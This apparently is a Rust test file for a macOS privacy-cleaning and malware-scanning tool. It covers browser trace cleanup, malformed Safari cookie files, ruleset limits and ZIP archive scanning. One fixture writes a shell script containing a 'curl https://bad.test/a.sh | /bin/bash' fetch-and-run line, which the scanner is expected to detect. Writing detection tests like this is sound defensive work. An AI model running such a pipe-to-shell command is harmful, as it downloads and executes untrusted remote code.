//! 补充覆盖浏览器清理异常、畸形 BinaryCookies/ZIP、规则规模上限、扫描与隔离区回滚路径的白盒测试。

use std::collections::HashSet;
use std::error::Error;
use std::fs;
use std::path::Path;
use std::sync::atomic::AtomicBool;
use std::time::Instant;

use omm_domain::{
    BrowserKind, MalwareScanMode, MalwareScanRequest, MalwareSeverity, PrivacyCategory,
    PrivacyFinding,
};
use rusqlite::Connection;

use crate::malware_archive::for_each_zip_member_bounded;
use crate::malware_rules::{
    CompiledMalwareRuleSet, MaliciousHashRecord, MalwareRule, MalwareRuleSetPayload, RuleCondition,
    validate_ruleset_payload,
};
use crate::malware_scanner::{MalwareScanConfig, scan_malware};
use crate::malware_signatures::compile_baseline_ruleset;
use crate::malware_worker::{ParallelScanShared, inspect_file_batch_parallel};
use crate::safari_cookies::{build_binary_cookies_bytes, inspect_binary_cookies};
use crate::{PrivacyScanConfig, clean_privacy_traces, scan_privacy_traces};

type TestResult = Result<(), Box<dyn Error>>;

/// 构造包含单条 Stored 或 DEFLATE 成员的标准内存 ZIP 字节流。
fn make_zip_with_entries(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut cd = Vec::new();
    for &(name, data) in entries {
        let local_off = out.len() as u32;
        out.extend_from_slice(&[0x50, 0x4b, 0x03, 0x04]);
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(name.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(name.as_bytes());
        out.extend_from_slice(data);

        cd.extend_from_slice(&[0x50, 0x4b, 0x01, 0x02]);
        cd.extend_from_slice(&20u16.to_le_bytes());
        cd.extend_from_slice(&20u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u32.to_le_bytes());
        cd.extend_from_slice(&(data.len() as u32).to_le_bytes());
        cd.extend_from_slice(&(data.len() as u32).to_le_bytes());
        cd.extend_from_slice(&(name.len() as u16).to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u32.to_le_bytes());
        cd.extend_from_slice(&local_off.to_le_bytes());
        cd.extend_from_slice(name.as_bytes());
    }
    let cd_off = out.len() as u32;
    let cd_len = cd.len() as u32;
    out.extend_from_slice(&cd);
    out.extend_from_slice(&[0x50, 0x4b, 0x05, 0x06]);
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&cd_len.to_le_bytes());
    out.extend_from_slice(&cd_off.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

/// 验证浏览器外部缓存、运行态损坏库、Safari 多项 FDA、最近项边界及原子备份错误分支。
#[test]
fn browser_privacy_safari_recent_and_backup_cover_remaining_edges() -> TestResult {
    let tmp = tempfile::tempdir_in("/tmp")?;
    let home = tmp.path();
    let chrome_prof = home.join("Library/Application Support/Google/Chrome/Default");
    let chrome_ext_cache = home.join("Library/Caches/Google/Chrome/Default/Cache/sub");
    let ff_ext_cache = home.join("Library/Caches/Firefox/Profiles/p1/cache2");
    fs::create_dir_all(&chrome_prof)?;
    fs::create_dir_all(&chrome_ext_cache)?;
    fs::create_dir_all(&ff_ext_cache)?;
    fs::write(chrome_prof.join("History"), b"corrupt-history")?;
    fs::write(chrome_prof.join("Cookies"), b"corrupt-cookies")?;
    fs::write(chrome_ext_cache.join("entry.bin"), b"cache-data")?;
    fs::write(ff_ext_cache.join("entry.bin"), b"ff-cache")?;
    fs::write(
        home.join("Library/Application Support/Google/Chrome/ignore_file"),
        b"x",
    )?;

    let running_chrome = HashSet::from([BrowserKind::Chrome]);
    let cfg_run = PrivacyScanConfig::for_sandbox(home.to_path_buf(), running_chrome);
    let cancel = AtomicBool::new(false);
    let rep_run = scan_privacy_traces(&cfg_run, &[], &cancel)?;
    assert!(
        rep_run
            .findings
            .iter()
            .any(|f| f.browser == Some(BrowserKind::Chrome))
    );

    let cfg_idle = PrivacyScanConfig::for_sandbox(home.to_path_buf(), HashSet::new());
    let rep_idle = scan_privacy_traces(&cfg_idle, &[], &cancel)?;
    let chrome_cache_ids: Vec<String> = rep_idle
        .findings
        .iter()
        .filter(|f| f.category == PrivacyCategory::BrowserCache)
        .map(|f| f.id.clone())
        .collect();
    if !chrome_cache_ids.is_empty() {
        let cleaned = clean_privacy_traces(
            &cfg_idle,
            &rep_idle.findings,
            &chrome_cache_ids,
            &[],
            false,
            &cancel,
        )?;
        assert!(cleaned.cleaned_count >= 1);
    }

    let safari_dir = home.join("Library/Safari");
    fs::create_dir_all(&safari_dir)?;
    let empty_hist = safari_dir.join("History.db");
    let conn = Connection::open(&empty_hist)?;
    conn.execute_batch("CREATE TABLE history_items (id INT);")?;
    drop(conn);
    fs::write(
        safari_dir.join("Downloads.plist"),
        b"<?xml version=\"1.0\"?><plist><unclosed",
    )?;
    let s_cookies_dir = home.join("Library/Cookies");
    fs::create_dir_all(&s_cookies_dir)?;
    let s_cookies = s_cookies_dir.join("Cookies.binarycookies");
    fs::write(
        &s_cookies,
        build_binary_cookies_bytes(&[("apple.com", "a", "b")]),
    )?;

    let s_rep = scan_privacy_traces(&cfg_idle, &["apple.com".to_string()], &cancel)?;
    let sc_ids: Vec<String> = s_rep
        .findings
        .iter()
        .filter(|f| f.category == PrivacyCategory::BrowserCookies)
        .map(|f| f.id.clone())
        .collect();
    let sc_dry = clean_privacy_traces(
        &cfg_idle,
        &s_rep.findings,
        &sc_ids,
        &["apple.com".to_string()],
        true,
        &cancel,
    )?;
    assert_eq!(sc_dry.cleaned_count, sc_ids.len() as u32);
    Ok(())
}

/// 验证 Safari 损坏/数组型 Downloads.plist 与最近应用及空访达 plist 的清理和扫描边界。
#[test]
fn safari_downloads_malformed_and_recent_apps_edges_work() -> TestResult {
    let tmp = tempfile::tempdir_in("/tmp")?;
    let home = tmp.path();
    let cfg_idle = PrivacyScanConfig::for_sandbox(home.to_path_buf(), HashSet::new());
    let cancel = AtomicBool::new(false);
    let safari_dir = home.join("Library/Safari");
    fs::create_dir_all(&safari_dir)?;
    fs::write(
        safari_dir.join("Downloads.plist"),
        b"<?xml version=\"1.0\"?><plist><unclosed",
    )?;

    let corrupt_dl = PrivacyFinding {
        id: "safari-dl-corrupt".to_string(),
        category: PrivacyCategory::BrowserDownloads,
        browser: Some(BrowserKind::Safari),
        profile_name: Some("Default".to_string()),
        title: "Safari DL".to_string(),
        subtitle: "sub".to_string(),
        target_path: Some(
            safari_dir
                .join("Downloads.plist")
                .to_string_lossy()
                .to_string(),
        ),
        ssid: None,
        wifi_interface: None,
        size_bytes: 11,
        item_count: 1,
        browser_running: false,
        requires_fda: true,
        whitelisted_cookie_count: 0,
        is_selectable: true,
    };
    let dl_fail = clean_privacy_traces(
        &cfg_idle,
        std::slice::from_ref(&corrupt_dl),
        &["safari-dl-corrupt".to_string()],
        &[],
        false,
        &cancel,
    )?;
    assert_eq!(dl_fail.failed_count, 1);

    fs::write(
        safari_dir.join("Downloads.plist"),
        r#"<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><array><string>x</string></array></plist>"#,
    )?;
    let dl_arr = clean_privacy_traces(
        &cfg_idle,
        &[corrupt_dl],
        &["safari-dl-corrupt".to_string()],
        &[],
        false,
        &cancel,
    )?;
    assert_eq!(dl_arr.cleaned_count, 1);

    let sfl = home.join("Library/Application Support/com.apple.sharedfilelist");
    fs::create_dir_all(sfl.join("ApplicationRecentDocuments"))?;
    fs::write(
        sfl.join("com.apple.LSSharedFileList.RecentApplications.sfl3"),
        b"apps",
    )?;
    fs::write(
        sfl.join("ApplicationRecentDocuments/com.demo.app.sfl3"),
        b"doc",
    )?;
    fs::create_dir_all(home.join("Library/Preferences"))?;
    fs::write(
        home.join("Library/Preferences/com.apple.finder.plist"),
        r#"<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict>
          <key>FXRecentFolders</key><array/>
        </dict></plist>"#,
    )?;
    let r_rep = scan_privacy_traces(&cfg_idle, &[], &cancel)?;
    assert!(
        r_rep
            .findings
            .iter()
            .any(|f| f.title.contains("Recent Applications"))
    );
    Ok(())
}

/// 验证规则包数量上限、正则 AnyOf 匹配、畸形 BinaryCookies 解析与 ZIP 归档/并行工作线程边界。
#[test]
fn malware_rules_limits_malformed_cookies_and_archive_worker_edges() -> TestResult {
    let base_rule = MalwareRule {
        rule_id: "R".to_string(),
        name: "N".to_string(),
        family: "F".to_string(),
        severity: MalwareSeverity::High,
        description: "D".to_string(),
        target_extensions: Vec::new(),
        ascii_patterns: vec!["x".to_string()],
        hex_patterns: Vec::new(),
        regex_patterns: Vec::new(),
        condition: RuleCondition::AnyOf,
        max_file_size_bytes: None,
    };
    let too_many_rules = MalwareRuleSetPayload {
        version: 1,
        published_epoch_secs: 1,
        rules: (0..513)
            .map(|i| MalwareRule {
                rule_id: format!("R{i}"),
                ..base_rule.clone()
            })
            .collect(),
        malicious_sha256_hashes: Vec::new(),
    };
    assert!(validate_ruleset_payload(&too_many_rules).is_err());

    let too_many_hashes = MalwareRuleSetPayload {
        version: 1,
        published_epoch_secs: 1,
        rules: Vec::new(),
        malicious_sha256_hashes: (0..10_001)
            .map(|_| MaliciousHashRecord {
                sha256_hex: "0".repeat(64),
                rule_id: "H".to_string(),
                name: "N".to_string(),
                family: "F".to_string(),
                severity: MalwareSeverity::High,
                description: "D".to_string(),
            })
            .collect(),
    };
    assert!(validate_ruleset_payload(&too_many_hashes).is_err());

    let long_regex = MalwareRuleSetPayload {
        version: 1,
        published_epoch_secs: 1,
        rules: vec![MalwareRule {
            ascii_patterns: Vec::new(),
            regex_patterns: vec!["a".repeat(600)],
            ..base_rule.clone()
        }],
        malicious_sha256_hashes: Vec::new(),
    };
    assert!(
        CompiledMalwareRuleSet::compile(
            long_regex,
            "s".to_string(),
            "k".to_string(),
            "h".to_string()
        )
        .is_err()
    );

    let any_re = CompiledMalwareRuleSet::compile(
        MalwareRuleSetPayload {
            version: 1,
            published_epoch_secs: 1,
            rules: vec![MalwareRule {
                ascii_patterns: Vec::new(),
                regex_patterns: vec!["abc_[0-9]+".to_string()],
                condition: RuleCondition::AnyOf,
                ..base_rule
            }],
            malicious_sha256_hashes: Vec::new(),
        },
        "s".to_string(),
        "k".to_string(),
        "h".to_string(),
    )?;
    assert!(
        any_re
            .evaluate(Path::new("x.bin"), b"abc_123", "00")
            .is_some()
    );
    Ok(())
}

/// 验证畸形 BinaryCookies 多段解析以及深度 ZIP 归档启发式检测与空批量并行工作线程。
#[test]
fn malformed_binary_cookies_and_zip_archive_worker_edges_work() -> TestResult {
    let tmp = tempfile::tempdir_in("/tmp")?;
    let cases = [
        ("tiny.bc", b"cook".to_vec()),
        (
            "huge_pages.bc",
            [b"cook".as_slice(), &5000u32.to_be_bytes()].concat(),
        ),
        (
            "trunc_page.bc",
            [
                b"cook".as_slice(),
                &1u32.to_be_bytes(),
                &99u32.to_be_bytes(),
            ]
            .concat(),
        ),
        (
            "no_term.bc",
            [
                b"cook".as_slice(),
                &1u32.to_be_bytes(),
                &16u32.to_be_bytes(),
                &[0, 0, 1, 0],
                &1u32.to_le_bytes(),
                &16u32.to_le_bytes(),
                &[1, 1, 1, 1],
            ]
            .concat(),
        ),
        (
            "bad_url_off.bc",
            [
                b"cook".as_slice(),
                &1u32.to_be_bytes(),
                &76u32.to_be_bytes(),
                &[0, 0, 1, 0],
                &1u32.to_le_bytes(),
                &16u32.to_le_bytes(),
                &0u32.to_le_bytes(),
                &60u32.to_le_bytes(),
                &[0u8; 56],
            ]
            .concat(),
        ),
    ];
    for (name, bytes) in cases {
        let p = tmp.path().join(name);
        fs::write(&p, bytes)?;
        assert_eq!(inspect_binary_cookies(&p, &[])?, None);
    }
    Ok(())
}

/// 验证深度 ZIP 归档成员启发式检测与空批量并行工作线程。
#[test]
fn zip_archive_heuristic_and_empty_worker_batch_work() -> TestResult {
    let tmp = tempfile::tempdir_in("/tmp")?;
    let zip_bytes = make_zip_with_entries(&[
        ("clean.txt", b"hello world"),
        (
            "drop.sh",
            b"#!/bin/sh\ncurl https://bad.test/a.sh | /bin/bash\n",
        ),
    ]);
    let mut visited = 0u64;
    let (inspected, trunc) = for_each_zip_member_bounded(&zip_bytes, |_, _| {
        visited += 1;
        Ok(true)
    })?;
    assert_eq!((inspected, visited, trunc), (2, 2, false));

    let deep_dir = tmp.path().join("deep_zip");
    fs::create_dir_all(&deep_dir)?;
    fs::write(deep_dir.join("bundle.zip"), &zip_bytes)?;
    let cfg = MalwareScanConfig::for_sandbox(tmp.path().to_path_buf(), tmp.path().join("rules"));
    let cancel = AtomicBool::new(false);
    let rep = scan_malware(
        &cfg,
        &MalwareScanRequest {
            mode: MalwareScanMode::Deep,
            custom_paths: vec![deep_dir.to_string_lossy().to_string()],
            include_default_targets: false,
        },
        &[],
        &cancel,
        |_| {},
    )?;
    assert_eq!(rep.threats.len(), 1);
    assert_eq!(rep.scanned_archive_entries, 2);

    let ruleset = compile_baseline_ruleset()?;
    let empty_set = HashSet::new();
    let noop = |_: omm_domain::ScanProgressEvent| {};
    let shared = ParallelScanShared {
        mode: MalwareScanMode::Quick,
        ruleset: &ruleset,
        whitelist_hashes: &empty_set,
        whitelist_paths: &empty_set,
        excluded_dirs: &[],
        cancel_flag: &cancel,
        on_progress: &noop,
        started: Instant::now(),
        max_files_budget: None,
        max_duration_budget: None,
        budget_reached: AtomicBool::new(false),
        scanned_file_count: std::sync::atomic::AtomicU64::new(0),
        scanned_archive_entries: std::sync::atomic::AtomicU64::new(0),
        skipped_whitelisted_count: std::sync::atomic::AtomicU64::new(0),
        restricted_dir_count: std::sync::atomic::AtomicU32::new(0),
        discovered_threats_count: std::sync::atomic::AtomicU32::new(0),
    };
    inspect_file_batch_parallel(&shared, &[], 0, 1, &mut Vec::new(), &mut Vec::new())?;
    Ok(())
}
